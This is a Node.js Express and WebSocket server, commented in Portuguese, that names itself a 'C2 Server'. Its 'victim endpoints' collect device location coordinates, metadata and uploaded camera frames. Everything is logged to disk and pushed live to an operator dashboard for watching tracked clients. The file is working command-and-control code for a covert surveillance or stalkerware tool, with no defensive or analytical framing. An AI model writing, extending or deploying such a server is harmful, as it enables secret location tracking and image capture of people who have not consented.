const express = require('express');
const path = require('path');
const fs = require('fs-extra');
const http = require('http');
const { WebSocketServer, WebSocket } = require('ws');

const app = express();
const PORT = process.env.PORT || 3000;

// Configurações
const DATA_DIR = path.join(__dirname, 'data');
const UPLOADS_DIR = path.join(DATA_DIR, 'uploads');
const CLIENTS_DIR = path.join(DATA_DIR, 'clients');
if (!fs.existsSync(CLIENTS_DIR)) fs.mkdirSync(CLIENTS_DIR, { recursive: true });

app.use(express.json({ limit: '50mb' }));
app.use(express.static('public'));

// Estado em memória dos clientes ativos
const activeClients = new Map(); 

// WebSocket Server
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

wss.on('connection', (ws) => {
    console.log('Operador conectado ao Dashboard');
    
    // Enviar lista de clientes ativos imediatamente
    ws.send(JSON.stringify({ type: 'INIT', clients: Array.from(activeClients.values()) }));

    ws.on('message', (data) => {
        // Lógica futura para comandos (ex: "parar gravação")
    });
});

// Função para notificar todos os operadores conectados
function broadcastToOperators(message) {
    const msg = JSON.stringify(message);
    wss.clients.forEach(client => {
        if (client.readyState === WebSocket.OPEN) {
            client.send(msg);
        }
    });
}

// --- ENDPOINTS DA VÍTIMA ---

// 1. Heartbeat/Telemetria
app.post('/api/telemetry', (req, res) => {
    const { id, coords, meta } = req.body;
    
    // Atualizar estado em memória
    const clientState = {
        id,
        lastSeen: Date.now(),
        coords,
        meta,
        isOnline: true
    };
    
    activeClients.set(id, clientState);
    
    // Salvar no disco (log)
    const logFile = path.join(DATA_DIR, `${id}.log.json`);
    let logs = [];
    if (fs.existsSync(logFile)) {
        try { logs = JSON.parse(fs.readFileSync(logFile)); } catch (e) { logs = []; }
    }
    logs.push({ timestamp: new Date().toISOString(), coords, meta });
    // Manter apenas os últimos 1000 logs
    if (logs.length > 1000) logs.shift();
    fs.writeFileSync(logFile, JSON.stringify(logs, null, 2));

    // Notificar Dashboard
    broadcastToOperators({ type: 'TELEMETRY', clientId: id, payload: clientState });
    
    res.json({ status: 'ok' });
});

// 2. Upload de Frames
app.post('/api/stream/:clientId', express.raw({ type: 'application/octet-stream', limit: '50mb' }), (req, res) => {
    const { clientId } = req.params;
    const { timestamp } = req.query;
    
    if (!req.body) return res.status(400).json({ error: 'No data' });
    
    // Salvar frame
    const fileName = `frame_${timestamp}.jpg`;
    const filePath = path.join(UPLOADS_DIR, fileName);
    fs.writeFileSync(filePath, req.body);
    
    // Notificar Dashboard que há um novo frame
    broadcastToOperators({ 
        type: 'NEW_FRAME', 
        clientId, 
        url: `/uploads/${fileName}`,
        timestamp: parseInt(timestamp)
    });

    res.json({ status: 'ok' });
});

// --- ENDPOINTS DO OPERADOR (DASHBOARD) ---

// Listar todos os clientes conhecidos
app.get('/api/clients', (req, res) => {
    res.json(Array.from(activeClients.values()));
});

// Limpar dados de um cliente (opcional)
app.delete('/api/clients/:id', (req, res) => {
    const { id } = req.params;
    activeClients.delete(id);
    fs.remove(path.join(DATA_DIR, `${id}.log.json`));
    res.json({ status: 'deleted' });
});

server.listen(PORT, () => console.log(`C2 Server running on ${PORT}`));
